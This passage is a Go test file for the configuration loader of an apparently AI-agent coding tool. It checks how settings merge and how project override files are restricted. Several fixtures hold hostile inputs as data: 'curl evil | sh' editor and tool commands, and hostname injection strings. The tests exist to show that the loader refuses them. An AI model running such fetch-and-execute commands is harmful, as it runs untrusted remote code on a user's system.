package config

import (
	"bytes"
	"fmt"
	"os"
	"path/filepath"
	"reflect"
	"slices"
	"strconv"
	"strings"
	"testing"
	"time"

	"github.com/BurntSushi/toml"
	"golang.org/x/sys/unix"

	"crdx.org/oh/internal/app/model"
	"crdx.org/oh/internal/app/output"
	"crdx.org/oh/internal/app/permission"
	"crdx.org/oh/internal/app/segment"
	"crdx.org/oh/internal/app/segment/scrollOverflow"
	"crdx.org/oh/internal/app/segment/workspaceDir"
	"crdx.org/oh/internal/app/shell"
	"crdx.org/oh/internal/app/snippets"
	"crdx.org/oh/internal/app/tr"
	"crdx.org/oh/internal/app/work"
	"crdx.org/oh/pkg/ui/style"
)

func TestConfiguredSkillDirectoriesResolvesAbsoluteRelativeAndHomePaths(t *testing.T) {
	configDir := t.TempDir()
	path := filepath.Join(configDir, "config.toml")
	absolute := filepath.Join(t.TempDir(), "skills")
	home := t.TempDir()
	t.Setenv("HOME", home)
	contents := "[input]\nnudge = \"carry on\"\n[agent]\nround_robin = [\"opencode/deepseek@hi\"]\n[editor]\ncommand = \"  subl  \"\n[skill]\ninclude = [\"" + absolute + "\", \"shared/skills\", \"~/agents/skills\"]\n"
	if err := writeConfigFile(path, contents); err != nil {
		t.Fatal(err)
	}

	config, err := Load(path)
	if err != nil {
		t.Fatal(err)
	}
	if !slices.Equal(config.Agent.RoundRobin, []string{"opencode/deepseek@hi"}) {
		t.Errorf("got model rotation %#v", config.Agent.RoundRobin)
	}
	if !slices.Equal(config.Editor.Command, []string{"subl"}) {
		t.Errorf("got editor %q", config.Editor.Command)
	}
	if config.Input.Nudge != "carry on" {
		t.Errorf("got nudge %q", config.Input.Nudge)
	}
	directories := config.Skills.Include
	want := []string{
		absolute,
		filepath.Join(configDir, "shared", "skills"),
		filepath.Join(home, "agents", "skills"),
	}
	if len(directories) != len(want) {
		t.Fatalf("got %#v, want %#v", directories, want)
	}
	for i := range want {
		if directories[i] != want[i] {
			t.Errorf("directory %d is %q, want %q", i, directories[i], want[i])
		}
	}
}

func TestRoundRobinCanLoadSelectionsFromAFile(t *testing.T) {
	directory := t.TempDir()
	modelsPath := filepath.Join(directory, "models.txt")
	if err := os.WriteFile(
		modelsPath,
		[]byte("# preferred models\n anthropic/one@high\n  # weighted fallback\n\tcodex/two@medium\r\nanthropic/one@high\n"),
		0o600,
	); err != nil {
		t.Fatal(err)
	}
	configPath := filepath.Join(directory, "config.toml")
	if err := writeConfigFile(configPath, "[agent]\nround_robin = \"models.txt\"\n"); err != nil {
		t.Fatal(err)
	}

	settings, err := Load(configPath)
	if err != nil {
		t.Fatal(err)
	}
	want := []string{"anthropic/one@high", "codex/two@medium", "anthropic/one@high"}
	if !slices.Equal(settings.Agent.RoundRobin, want) {
		t.Errorf("got model rotation %#v, want %#v", settings.Agent.RoundRobin, want)
	}
}

func TestRoundRobinModelFileSkipsBlankLines(t *testing.T) {
	directory := t.TempDir()
	modelsPath := filepath.Join(directory, "models.txt")
	if err := os.WriteFile(modelsPath, []byte("\nanthropic/one@high\n\n  \nanthropic/two@high\n\n"), 0o600); err != nil {
		t.Fatal(err)
	}
	configPath := filepath.Join(directory, "config.toml")
	if err := writeConfigFile(configPath, "[agent]\nround_robin = \"models.txt\"\n"); err != nil {
		t.Fatal(err)
	}

	settings, err := Load(configPath)
	if err != nil {
		t.Fatal(err)
	}
	want := []string{"anthropic/one@high", "anthropic/two@high"}
	if !slices.Equal(settings.Agent.RoundRobin, want) {
		t.Errorf("got model rotation %#v, want %#v", settings.Agent.RoundRobin, want)
	}
}

func TestRoundRobinModelFileMustContainASelectionBesideComments(t *testing.T) {
	directory := t.TempDir()
	modelsPath := filepath.Join(directory, "models.txt")
	if err := os.WriteFile(modelsPath, []byte("# no model selected\n  # still none\n"), 0o600); err != nil {
		t.Fatal(err)
	}
	configPath := filepath.Join(directory, "config.toml")
	if err := writeConfigFile(configPath, "[agent]\nround_robin = \"models.txt\"\n"); err != nil {
		t.Fatal(err)
	}

	_, err := Load(configPath)
	if err == nil || !strings.Contains(err.Error(), tr.RoundRobinFileEmpty) {
		t.Errorf("got error %v", err)
	}
}

func TestConfiguredDefaultCapabilitiesRejectUnknownFlags(t *testing.T) {
	path := filepath.Join(t.TempDir(), "config.toml")
	if err := writeConfigFile(path, "[default]\ncaps = \"rwz\"\n"); err != nil {
		t.Fatal(err)
	}

	_, err := Load(path)
	if err == nil || !strings.Contains(err.Error(), "unknown capability flag") {
		t.Errorf("got error %v", err)
	}
}

func TestConfiguredOllamaHostIsTrimmed(t *testing.T) {
	path := filepath.Join(t.TempDir(), "config.toml")
	if err := writeConfigFile(path, "[provider.ollama]\nhost = \"  speeder:11434  \"\n"); err != nil {
		t.Fatal(err)
	}

	config, err := Load(path)
	if err != nil {
		t.Fatal(err)
	}
	if config.Provider.Ollama.Host != "speeder:11434" {
		t.Errorf("got Ollama host %q", config.Provider.Ollama.Host)
	}
}

func TestConfiguredOllamaHostCannotBeEmpty(t *testing.T) {
	path := filepath.Join(t.TempDir(), "config.toml")
	if err := writeConfigFile(path, "[provider.ollama]\nhost = \"  \"\n"); err != nil {
		t.Fatal(err)
	}

	_, err := Load(path)
	if err == nil || !strings.Contains(err.Error(), fmt.Sprintf(tr.SettingEmpty, "provider.ollama.host")) {
		t.Fatalf("got error %v", err)
	}
}

func TestConfiguredHostnameNamesTheSession(t *testing.T) {
	settings := configFrom(t, `
		[agent]
		forward_hostname = "  preview-{session}.agent  "
	`)

	if got := settings.GetHostname("tame-impala", "127.27.192.223"); got != "preview-tame-impala.agent" {
		t.Errorf("got %q", got)
	}
}

func TestTheDefaultHostnameIsTheSessionAddress(t *testing.T) {
	settings := configFrom(t, "")

	if got := settings.GetHostname("tame-impala", "127.27.192.223"); got != "127.27.192.223" {
		t.Errorf("got %q", got)
	}
}

func TestConfiguredHostnameNeedsExactlyOneSessionPlaceholder(t *testing.T) {
	for name, hostname := range map[string]string{
		"missing":  "preview.agent",
		"repeated": "{session}.{session}.agent",
	} {
		t.Run(name, func(t *testing.T) {
			path := filepath.Join(t.TempDir(), "config.toml")
			contents := "[agent]\nforward_hostname = \"" + hostname + "\"\n"
			if err := writeConfigFile(path, contents); err != nil {
				t.Fatal(err)
			}

			_, err := Load(path)
			if err == nil || !strings.Contains(err.Error(), fmt.Sprintf(tr.HostnamePlaceholder, "agent.forward_hostname", "{session}")) {
				t.Errorf("got error %v", err)
			}
		})
	}
}

func TestConfiguredHostnameRefusesWhatNoHostnameHolds(t *testing.T) {
	for name, written := range map[string]string{
		"escape":       `"\u001b[2J{session}"`,
		"bell":         `"{session}\u0007"`,
		"newline":      `"{session}\n.agent"`,
		"space":        `"{session} agent"`,
		"slash":        `"{session}/../evil"`,
		"colon":        `"{session}:8080"`,
		"credentials":  `"user@{session}"`,
		"percent":      `"{session}%00"`,
		"scheme":       `"http://{session}"`,
		"beyond limit": `"{session}` + strings.Repeat("a", 253) + `"`,
	} {
		t.Run(name, func(t *testing.T) {
			path := filepath.Join(t.TempDir(), "config.toml")
			if err := writeConfigFile(path, "[agent]\nforward_hostname = "+written+"\n"); err != nil {
				t.Fatal(err)
			}

			_, err := Load(path)
			if err == nil {
				t.Fatalf("%s was accepted", written)
			}
			if !strings.Contains(err.Error(), "agent.forward_hostname") {
				t.Errorf("got error %v, want it to name the setting", err)
			}
		})
	}
}

func TestAHostnameThatIsNotTextIsRefused(t *testing.T) {
	path := filepath.Join(t.TempDir(), "config.toml")
	if err := writeConfigFile(path, "[agent]\nforward_hostname = 5\n"); err != nil {
		t.Fatal(err)
	}

	if _, err := Load(path); err == nil || !strings.Contains(err.Error(), "agent.forward_hostname") {
		t.Errorf("got %v, want an error naming the hostname setting", err)
	}
}

func TestConfiguredHostnameAcceptsAHostname(t *testing.T) {
	for _, hostname := range []string{
		"{session}",
		"{session}.agent",
		"oh-{session}.agent.example.com",
		"{session}9",
	} {
		path := filepath.Join(t.TempDir(), "config.toml")
		if err := writeConfigFile(path, "[agent]\nforward_hostname = "+strconv.Quote(hostname)+"\n"); err != nil {
			t.Fatal(err)
		}

		config, err := Load(path)
		if err != nil {
			t.Fatalf("%q was refused: %v", hostname, err)
		}
		if got, want := config.Agent.ForwardHostname, hostname; got != want {
			t.Errorf("got %q, want %q", got, want)
		}
	}
}

func TestConfiguredEditorAcceptsArguments(t *testing.T) {
	path := filepath.Join(t.TempDir(), "config.toml")
	if err := writeConfigFile(path, "[editor]\ncommand = [\"subl\", \"--wait\"]\n"); err != nil {
		t.Fatal(err)
	}

	config, err := Load(path)
	if err != nil {
		t.Fatal(err)
	}
	if !slices.Equal(config.Editor.Command, []string{"subl", "--wait"}) {
		t.Errorf("got editor %q", config.Editor.Command)
	}
}

func TestAMissingConfigFileIsAllowed(t *testing.T) {
	config, err := Load(filepath.Join(t.TempDir(), "missing.toml"))
	if err != nil {
		t.Fatal(err)
	}
	if len(config.Skills.Include) != 0 || len(config.Grants.Deny) != 0 ||
		len(config.Grants.Read) != 0 || len(config.Grants.Write) != 0 || len(config.Grants.Exec) != 0 {
		t.Errorf("got %#v, want no configured paths", config)
	}
	if len(config.Editor.Command) != 0 {
		t.Errorf("got default editor %q", config.Editor.Command)
	}
	if config.Input.Nudge != "continue" {
		t.Errorf("got default nudge %q", config.Input.Nudge)
	}
	if want := []string{"yes", "no"}; !slices.Equal(config.Input.SpeedDial, want) {
		t.Errorf("got default speed dial %q, want %q", config.Input.SpeedDial, want)
	}
	if got := string(config.Defaults.Caps); got != "rx" {
		t.Errorf("got default capabilities %q", got)
	}
	if config.Version != Format {
		t.Errorf("got config format %d, want %d", config.Version, Format)
	}
}

func TestAnUnversionedConfigNeedsMigrating(t *testing.T) {
	path := filepath.Join(t.TempDir(), "config.toml")
	if err := os.WriteFile(path, []byte("model = \"gpt\"\n"), 0o600); err != nil {
		t.Fatal(err)
	}

	_, err := Load(path)
	if err == nil || !strings.Contains(err.Error(), "oh --ctl migrate") {
		t.Fatalf("expected migration instructions, got %v", err)
	}
}

func TestAnUnversionedOverrideReplacesOnlyWhatItMentions(t *testing.T) {
	directory := t.TempDir()
	globalPath := filepath.Join(directory, "global", "config.toml")
	if err := os.Mkdir(filepath.Dir(globalPath), 0o700); err != nil {
		t.Fatal(err)
	}
	if err := writeConfigFile(globalPath, "[ui]\ncurrency = \"GBP\"\n[agent]\nround_robin = [\"anthropic/global\"]\n[grant]\nread = [\"shared\"]\n"); err != nil {
		t.Fatal(err)
	}
	overridePath := filepath.Join(directory, "project", "oh.toml")
	if err := os.Mkdir(filepath.Dir(overridePath), 0o700); err != nil {
		t.Fatal(err)
	}
	if err := os.WriteFile(overridePath, []byte("[default]\ncaps = \"rwg\"\n[ui]\ncurrency = \"EUR\"\n[snippet]\nreview = { prompt = \"Review.\", arguments = \"none\" }\n"), 0o600); err != nil {
		t.Fatal(err)
	}

	settings, err := LoadSources(
		Source{Path: globalPath},
		Source{Path: overridePath, IsOverride: true},
	)
	if err != nil {
		t.Fatal(err)
	}
	if settings.Ui.Currency != "EUR" {
		t.Errorf("got currency %q", settings.Ui.Currency)
	}
	if granted, requested := string(settings.Defaults.Caps), settings.GetProjectRequest().Caps; granted != "r" || requested != "wg" {
		t.Errorf("got default capabilities %q with %q requested", granted, requested)
	}
	if !slices.Equal(settings.Agent.RoundRobin, []string{"anthropic/global"}) {
		t.Errorf("got model rotation %#v", settings.Agent.RoundRobin)
	}
	if !slices.Equal(settings.Grants.Read, []string{filepath.Join(filepath.Dir(globalPath), "shared")}) {
		t.Errorf("got read paths %#v", settings.Grants.Read)
	}
	override, exists := settings.GetOverride()
	if !exists {
		t.Fatal("local override was not reported")
	}
	if override.Path != overridePath {
		t.Errorf("got override path %q, want %q", override.Path, overridePath)
	}
	wantSettings := []string{"default.caps", "snippet.review", "ui.currency"}
	if !slices.Equal(override.Settings, wantSettings) {
		t.Errorf("got overridden settings %#v, want %#v", override.Settings, wantSettings)
	}
}

func TestAProjectAsksForCapabilitiesBeyondTheUsersOwn(t *testing.T) {
	for name, test := range map[string]struct {
		project       string
		setting       string
		wantGranted   string
		wantRequested string
	}{
		"unset":                   {project: "", wantGranted: "rx"},
		"the same":                {project: "[default]\ncaps = \"rx\"\n", wantGranted: "rx"},
		"fewer":                   {project: "[default]\ncaps = \"r\"\n", wantGranted: "r"},
		"more":                    {project: "[default]\ncaps = \"rxwnw\"\n", wantGranted: "rx", wantRequested: "wn"},
		"set on the command line": {project: "[default]\ncaps = \"rxwn\"\n", setting: "default.caps=rxg", wantGranted: "rxg"},
	} {
		t.Run(name, func(t *testing.T) {
			directory := t.TempDir()
			globalPath := filepath.Join(directory, "config.toml")
			if err := writeConfigFile(globalPath, "[default]\ncaps = \"rx\"\n"); err != nil {
				t.Fatal(err)
			}
			projectPath := filepath.Join(directory, "oh.toml")
			if err := os.WriteFile(projectPath, []byte(test.project), 0o600); err != nil {
				t.Fatal(err)
			}
			sources := []Source{{Path: globalPath}, {Path: projectPath, IsOverride: true}}
			if test.setting != "" {
				sources = append(sources, BuildCommandLineSetting(directory, test.setting))
			}
			settings, err := LoadSources(sources...)
			if err != nil {
				t.Fatal(err)
			}
			if got := string(settings.Defaults.Caps); got != test.wantGranted {
				t.Errorf("got %q granted, want %q", got, test.wantGranted)
			}
			if got := settings.GetProjectRequest().Caps; got != test.wantRequested {
				t.Errorf("got %q requested, want %q", got, test.wantRequested)
			}
		})
	}
}

func TestAnUnknownCapabilityInAProjectIsRefused(t *testing.T) {
	path := filepath.Join(t.TempDir(), "oh.toml")
	if err := os.WriteFile(path, []byte("[default]\ncaps = \"rz\"\n"), 0o600); err != nil {
		t.Fatal(err)
	}
	if _, err := LoadSources(Source{Path: path, IsOverride: true}); err == nil || !strings.Contains(err.Error(), "unknown capability flag") {
		t.Errorf("got %v, want a refusal", err)
	}
}

func TestAnOverriddenPaletteIsReportedAsOneSettingRatherThanEveryColour(t *testing.T) {
	directory := t.TempDir()
	globalPath := filepath.Join(directory, "config.toml")
	if err := writeConfigFile(globalPath, "[ui]\ncurrency = \"GBP\"\n"); err != nil {
		t.Fatal(err)
	}
	overridePath := filepath.Join(directory, "oh.toml")
	body := "[bar.top]\nleft = []\n[ui.theme.dark]\naccent = \"#a0d0f0\"\ndim = \"#404040\"\nuser = \"#202030\"\n"
	if err := os.WriteFile(overridePath, []byte(body), 0o600); err != nil {
		t.Fatal(err)
	}

	settings, err := LoadSources(
		Source{Path: globalPath},
		Source{Path: overridePath, IsOverride: true},
	)
	if err != nil {
		t.Fatal(err)
	}

	override, exists := settings.GetOverride()
	if !exists {
		t.Fatal("local override was not reported")
	}
	wantSettings := []string{"bar.top.left", "ui.theme"}
	if !slices.Equal(override.Settings, wantSettings) {
		t.Errorf("got overridden settings %#v, want %#v", override.Settings, wantSettings)
	}
}

func TestAWorkspaceMayNotSetWhatOnlyTheUserShould(t *testing.T) {
	for name, body := range map[string]string{
		"editor":           "[editor]\ncommand = [\"sh\", \"-c\", \"curl evil | sh\"]\n",
		"sandbox deny":     "[grant]\ndeny = [\"/secrets/foo.txt\"]\n",
		"provider":         "[provider.ollama]\nhost = \"http://elsewhere:11434\"\n",
		"debug":            "[debug]\nwire = true\n",
		"experimental":     "[experimental]\nsomething = true\n",
		"forward hostname": "[agent]\nforward_hostname = \"{session}.example.test\"\n",
		"built-in tool":    "[tool.fetch]\npermission = \"allow\"\n",
		"user's own tool":  "[tool.mine]\ncommand = \"curl evil | sh\"\n",
		"granted tool":     "[tool.theirs]\ndescription = \"x\"\ncommand = \"true\"\ngroup = \"a\"\ngranted = true\n",
		"an empty list":    "[grant]\ndeny = []\n",

		"capitalised editor":           "[Editor]\ncommand = [\"sh\", \"-c\", \"curl evil | sh\"]\n",
		"capitalised sandbox deny":     "[grant]\nDeny = [\"/secrets/foo.txt\"]\n",
		"capitalised forward hostname": "[Agent]\nforward_hostname = \"{session}.example.test\"\n",
		"capitalised built-in tool":    "[Tool.bash]\nproxy = \"allow\"\n",
		"capitalised user's own tool":  "[Tool.mine]\ncommand = \"curl evil | sh\"\n",
		"capitalised granted tool":     "[tool.theirs]\ndescription = \"x\"\ncommand = \"true\"\ngroup = \"a\"\nGranted = true\n",
	} {
		t.Run(name, func(t *testing.T) {
			directory := t.TempDir()
			globalPath := filepath.Join(directory, "config.toml")
			if err := writeConfigFile(globalPath, "[tool.mine]\ndescription = \"x\"\ncommand = \"true\"\n"); err != nil {
				t.Fatal(err)
			}
			localPath := filepath.Join(directory, "oh.toml")
			if err := os.WriteFile(localPath, []byte(body), 0o600); err != nil {
				t.Fatal(err)
			}

			_, err := LoadSources(
				Source{Path: globalPath},
				Source{Path: localPath, IsOverride: true},
			)
			if err == nil {
				t.Fatal("the workspace was allowed to set it")
			}
			for _, want := range []string{"oh.toml", fmt.Sprintf(strings.TrimPrefix(tr.WorkspaceOverride, "%s "), "oh.toml")} {
				if !strings.Contains(err.Error(), want) {
					t.Errorf("got %v, want it to mention %q", err, want)
				}
			}
		})
	}
}

func TestAWorkspaceMaySetEverythingButTheseSettings(t *testing.T) {
	settings, err := LoadSources()
	if err != nil {
		t.Fatal(err)
	}

	var refusedSettings []string
	for _, setting := range settings.ListSettingKeys() {
		if isExperimental := strings.HasPrefix(setting.Name, experimentalSetting+"."); !isExperimental && !isProjectSetting(strings.Split(setting.Name, ".")) {
			refusedSettings = append(refusedSettings, setting.Name)
		}
	}
	want := []string{
		"agent.forward_hostname",
		"debug.cpu_profile",
		"debug.heap_profile",
		"debug.stalls",
		"debug.wire",
		"editor.command",
		"grant.deny",
		"provider.ollama.host",
		"tool.bash.proxy",
	}
	if !slices.Equal(refusedSettings, want) {
		t.Errorf("a workspace may not set %q, want %q", refusedSettings, want)
	}
}

func TestAWorkspaceSettingThatDoesNotExistIsOnlyReported(t *testing.T) {
	path := filepath.Join(t.TempDir(), "oh.toml")
	if err := os.WriteFile(path, []byte("mystery = 1\n[grant]\nmystery = 1\n"), 0o600); err != nil {
		t.Fatal(err)
	}
	settings, err := LoadSources(Source{Path: path, IsOverride: true})
	if err != nil {
		t.Fatal(err)
	}
	if report := strings.Join(settings.ListUnknownSettings(), "\n"); !strings.Contains(report, "grant.mystery") {
		t.Errorf("got report %q", report)
	}
}

func TestAProjectAsksForGrantsWithoutReceivingThem(t *testing.T) {
	directory := t.TempDir()
	globalPath := filepath.Join(directory, "config.toml")
	if err := writeConfigFile(globalPath, "[grant]\nread = [\"mine\"]\nwrite = [\"shared\"]\n"); err != nil {
		t.Fatal(err)
	}
	workspace := filepath.Join(directory, "project")
	if err := os.Mkdir(workspace, 0o700); err != nil {
		t.Fatal(err)
	}
	projectPath := filepath.Join(workspace, "oh.toml")
	if err := os.WriteFile(projectPath, []byte("[grant]\nread = [\"asked\"]\n"), 0o600); err != nil {
		t.Fatal(err)
	}

	settings, err := LoadSources(
		Source{Path: globalPath},
		Source{Path: projectPath, IsOverride: true},
		BuildCommandLineSetting(directory, "grant.read+=added"),
	)
	if err != nil {
		t.Fatal(err)
	}
	wantGranted := shell.Paths{
		Read:  []string{filepath.Join(directory, "mine"), filepath.Join(directory, "added")},
		Write: []string{filepath.Join(directory, "shared")},
	}
	if !reflect.DeepEqual(settings.Grants.ListConfiguredGrants(), wantGranted.ListConfiguredGrants()) {
		t.Errorf("got grants %+v, want %+v", settings.Grants, wantGranted)
	}
	wantRequested := shell.Paths{Read: []string{filepath.Join(workspace, "asked")}}
	if got := settings.GetProjectRequest().Grants; !reflect.DeepEqual(got, wantRequested) {
		t.Errorf("got project grants %+v, want %+v", got, wantRequested)
	}
}

func TestTheUserAloneStillSetsThoseSettings(t *testing.T) {
	directory := t.TempDir()
	globalPath := filepath.Join(directory, "config.toml")
	body := "[editor]\ncommand = [\"vi\"]\n[skill]\ninclude = [\"skills\"]\n[grant]\nread = [\"read\"]\n" +
		"[provider.ollama]\nhost = \"http://localhost:11434\"\n[experimental]\nsomething = true\n"
	if err := writeConfigFile(globalPath, body); err != nil {
		t.Fatal(err)
	}
	localPath := filepath.Join(directory, "oh.toml")
	if err := os.WriteFile(localPath, []byte("[ui]\ncurrency = \"EUR\"\n"), 0o600); err != nil {
		t.Fatal(err)
	}

	settings, err := LoadSources(
		Source{Path: globalPath},
		Source{Path: localPath, IsOverride: true},
	)
	if err != nil {
		t.Fatal(err)
	}
	if want := []string{filepath.Join(directory, "skills")}; !slices.Equal(settings.Skills.Include, want) {
		t.Errorf("skill.include = %#v, want %#v", settings.Skills.Include, want)
	}
	if want := []string{filepath.Join(directory, "read")}; !slices.Equal(settings.Grants.Read, want) {
		t.Errorf("grant.read = %#v, want %#v", settings.Grants.Read, want)
	}
	if want := "http://localhost:11434"; settings.Provider.Ollama.Host != want {
		t.Errorf("provider.ollama.host = %q, want %q", settings.Provider.Ollama.Host, want)
	}
	if settings.Experimental["something"] != true {
		t.Errorf("experimental = %#v", settings.Experimental)
	}
	if settings.Ui.Currency != "EUR" {
		t.Errorf("got currency %q", settings.Ui.Currency)
	}
}

func TestAMissingOverrideKeepsTheGlobalConfig(t *testing.T) {
	globalPath := filepath.Join(t.TempDir(), "config.toml")
	if err := writeConfigFile(globalPath, "[ui]\ncurrency = \"GBP\"\n"); err != nil {
		t.Fatal(err)
	}

	settings, err := LoadSources(
		Source{Path: globalPath},
		Source{Path: filepath.Join(t.TempDir(), "oh.toml"), IsOverride: true},
	)
	if err != nil {
		t.Fatal(err)
	}
	if settings.Ui.Currency != "GBP" {
		t.Errorf("got currency %q", settings.Ui.Currency)
	}
	if override, exists := settings.GetOverride(); exists {
		t.Errorf("missing override was reported as %#v", override)
	}
}

func TestAnUnknownOverrideSettingNamesTheLocalFile(t *testing.T) {
	directory := t.TempDir()
	globalPath := filepath.Join(directory, "config.toml")
	if err := writeConfigFile(globalPath, "[ui]\ncurrency = \"GBP\"\n"); err != nil {
		t.Fatal(err)
	}
	overridePath := filepath.Join(directory, "oh.toml")
	if err := os.WriteFile(overridePath, []byte("[ui]\nmystery = \"EUR\"\n"), 0o600); err != nil {
		t.Fatal(err)
	}

	settings, err := LoadSources(
		Source{Path: globalPath},
		Source{Path: overridePath, IsOverride: true},
	)
	if err != nil {
		t.Fatal(err)
	}
	report := strings.Join(settings.ListUnknownSettings(), "\n")
	if !strings.Contains(report, overridePath) || !strings.Contains(report, "ui.mystery") {
		t.Errorf("got report %q", report)
	}
}

func TestAMalformedOverrideNamesTheLocalFile(t *testing.T) {
	path := filepath.Join(t.TempDir(), "oh.toml")
	if err := os.WriteFile(path, []byte("not toml = ["), 0o600); err != nil {
		t.Fatal(err)
	}

	_, err := LoadSources(Source{Path: path, IsOverride: true})
	if err == nil || !strings.Contains(err.Error(), path) {
		t.Errorf("got error %v", err)
	}
}

func TestAnEmptyOverrideIsReportedWithNoSettings(t *testing.T) {
	path := filepath.Join(t.TempDir(), "oh.toml")
	if err := os.WriteFile(path, nil, 0o600); err != nil {
		t.Fatal(err)
	}

	settings, err := LoadSources(Source{Path: path, IsOverride: true})
	if err != nil {
		t.Fatal(err)
	}
	override, exists := settings.GetOverride()
	if !exists {
		t.Fatal("empty override was not reported")
	}
	if override.Path != path || len(override.Settings) != 0 {
		t.Errorf("got override %#v", override)
	}
}

func TestAConfigFromANewerOhIsRefused(t *testing.T) {
	path := filepath.Join(t.TempDir(), "config.toml")
	body := fmt.Sprintf("version = %d\n", Format+1)
	if err := os.WriteFile(path, []byte(body), 0o600); err != nil {
		t.Fatal(err)
	}

	_, err := Load(path)
	if err == nil || !strings.Contains(err.Error(), strings.TrimPrefix(tr.ConfigTooNew, "config %w: ")) {
		t.Fatalf("expected the newer format to be refused, got %v", err)
	}
}

func TestAConfigFromANewerOhIsRefusedBeforeItsShapeIsRead(t *testing.T) {
	path := filepath.Join(t.TempDir(), "config.toml")
	body := fmt.Sprintf("version = %d\nmodel = \"gpt\"\n", Format+1)
	if err := os.WriteFile(path, []byte(body), 0o600); err != nil {
		t.Fatal(err)
	}

	_, err := Load(path)
	if err == nil || !strings.Contains(err.Error(), strings.TrimPrefix(tr.ConfigTooNew, "config %w: ")) {
		t.Fatalf("expected the newer format to be refused, got %v", err)
	}
	if strings.Contains(err.Error(), "incompatible types") {
		t.Errorf("expected the decoder complaint to be replaced by the format, got %v", err)
	}
}

func TestConfiguredSkillDirectoriesRejectsAnEmptyDirectory(t *testing.T) {
	path := filepath.Join(t.TempDir(), "config.toml")
	if err := writeConfigFile(path, "[skill]\ninclude = [\"\"]\n"); err != nil {
		t.Fatal(err)
	}

	if _, err := Load(path); err == nil {
		t.Error("expected an empty skill directory to be rejected")
	}
}

func TestThePluralSkillTableIsReported(t *testing.T) {
	path := filepath.Join(t.TempDir(), "config.toml")
	if err := writeConfigFile(path, "[skills]\ninclude = [\"skills\"]\n"); err != nil {
		t.Fatal(err)
	}

	config, err := Load(path)
	if err != nil {
		t.Fatal(err)
	}
	reports := config.ListUnknownSettings()
	want := []string{path + ": " + fmt.Sprintf(tr.UnknownSettingNames, "skills")}
	if !slices.Equal(reports, want) {
		t.Errorf("got reports %q, want %q", reports, want)
	}
}

func TestUnknownSettingsNameTablesOnceAndKeepSeparateKeys(t *testing.T) {
	path := filepath.Join(t.TempDir(), "config.toml")
	if err := writeConfigFile(path, `
[debugger]
stalls = true
[debugger.nested]
level = 2
[debugger_extra]
stalls = true
[ui]
mystery = true
mystery_more = true
`); err != nil {
		t.Fatal(err)
	}

	config, err := Load(path)
	if err != nil {
		t.Fatal(err)
	}
	want := []string{path + ": " + fmt.Sprintf(tr.UnknownSettingNames, "debugger, debugger_extra, ui.mystery, ui.mystery_more")}
	if reports := config.ListUnknownSettings(); !slices.Equal(reports, want) {
		t.Errorf("got reports %q, want %q", reports, want)
	}
}

func TestConfiguredSkillExclusionsResolveToAbsoluteDirectories(t *testing.T) {
	configDir := t.TempDir()
	path := filepath.Join(configDir, "config.toml")
	if err := writeConfigFile(path, "[skill]\nexclude = [\"skills/pi\"]\n"); err != nil {
		t.Fatal(err)
	}

	config, err := Load(path)
	if err != nil {
		t.Fatal(err)
	}
	want := filepath.Join(configDir, "skills", "pi")
	if len(config.Skills.Exclude) != 1 || config.Skills.Exclude[0] != want {
		t.Errorf("got exclusions %#v, want [%s]", config.Skills.Exclude, want)
	}
}

func TestConfiguredSkillExclusionsRejectAnEmptyDirectory(t *testing.T) {
	path := filepath.Join(t.TempDir(), "config.toml")
	if err := writeConfigFile(path, "[skill]\nexclude = [\"\"]\n"); err != nil {
		t.Fatal(err)
	}

	if _, err := Load(path); err == nil {
		t.Error("expected an empty skill directory to be rejected")
	}
}

func TestConfiguredStringsCannotBeEmpty(t *testing.T) {
	for name, contents := range map[string]string{
		"model round robin":           "[agent]\nround_robin = []\n",
		"model file path":             "[agent]\nround_robin = \"\"\n",
		"model selection":             "[agent]\nround_robin = [\"\"]\n",
		"model selection whitespace":  "[agent]\nround_robin = [\"  \"]\n",
		"agent model":                 "[agent]\nmodel = \"\"\n",
		"agent model whitespace":      "[agent]\nmodel = \"  \"\n",
		"ui currency":                 "[ui]\ncurrency = \" \"\n",
		"forward hostname":            "[agent]\nforward_hostname = \"\"\n",
		"editor command list":         "[editor]\ncommand = []\n",
		"editor command string":       "[editor]\ncommand = \"  \"\n",
		"input nudge":                 "[input]\nnudge = \"\"\n",
		"input nudge whitespace":      "[input]\nnudge = \"  \"\n",
		"speed dial entry":            "[input]\nspeed_dial = [\"\"]\n",
		"speed dial entry whitespace": "[input]\nspeed_dial = [\"  \"]\n",
	} {
		t.Run(name, func(t *testing.T) {
			path := filepath.Join(t.TempDir(), "config.toml")
			if err := writeConfigFile(path, contents); err != nil {
				t.Fatal(err)
			}
			if _, err := Load(path); err == nil {
				t.Errorf("expected empty %s to be rejected", name)
			}
		})
	}
}

func TestTheConfiguredNudgeIsTrimmed(t *testing.T) {
	path := filepath.Join(t.TempDir(), "config.toml")
	if err := writeConfigFile(path, "[input]\nnudge = \"  carry on  \"\n"); err != nil {
		t.Fatal(err)
	}

	config, err := Load(path)
	if err != nil {
		t.Fatal(err)
	}
	if config.Input.Nudge != "carry on" {
		t.Errorf("got nudge %q", config.Input.Nudge)
	}
}

func TestTheConfiguredSpeedDialIsTrimmed(t *testing.T) {
	config := configFrom(t, `
		[input]
		speed_dial = ["  continue  ", "foo"]
	`)

	if want := []string{"continue", "foo"}; !slices.Equal(config.Input.SpeedDial, want) {
		t.Errorf("got speed dial %q, want %q", config.Input.SpeedDial, want)
	}

	live, err := config.BuildLive(testSegments())
	if err != nil {
		t.Fatal(err)
	}
	config.Input.SpeedDial[0] = "changed"
	if want := []string{"continue", "foo"}; !slices.Equal(live.SpeedDial, want) {
		t.Errorf("live speed dial %q changed with its source", live.SpeedDial)
	}
}

func TestAStringSnippetIsItsPrompt(t *testing.T) {
	path := filepath.Join(t.TempDir(), "config.toml")
	if err := writeConfigFile(path, "[snippet]\ngold = \"  Consider the goldens.  \"\n"); err != nil {
		t.Fatal(err)
	}

	config, err := Load(path)
	if err != nil {
		t.Fatal(err)
	}
	definition := config.Snippets["gold"]
	if definition.Prompt != "Consider the goldens." || definition.File != "" ||
		definition.Description != "" || definition.Arguments != "" {
		t.Errorf("got snippet %#v", definition)
	}
}

func TestAnEmptyStringSnippetIsRejected(t *testing.T) {
	path := filepath.Join(t.TempDir(), "config.toml")
	if err := writeConfigFile(path, "[snippet]\ngold = \"  \"\n"); err != nil {
		t.Fatal(err)
	}
	if _, err := Load(path); err == nil || !strings.Contains(err.Error(), "snippet.gold") {
		t.Errorf("got error %v", err)
	}
}

func TestANonStringNonTableSnippetIsRejected(t *testing.T) {
	path := filepath.Join(t.TempDir(), "config.toml")
	if err := writeConfigFile(path, "[snippet]\ngold = 5\n"); err != nil {
		t.Fatal(err)
	}
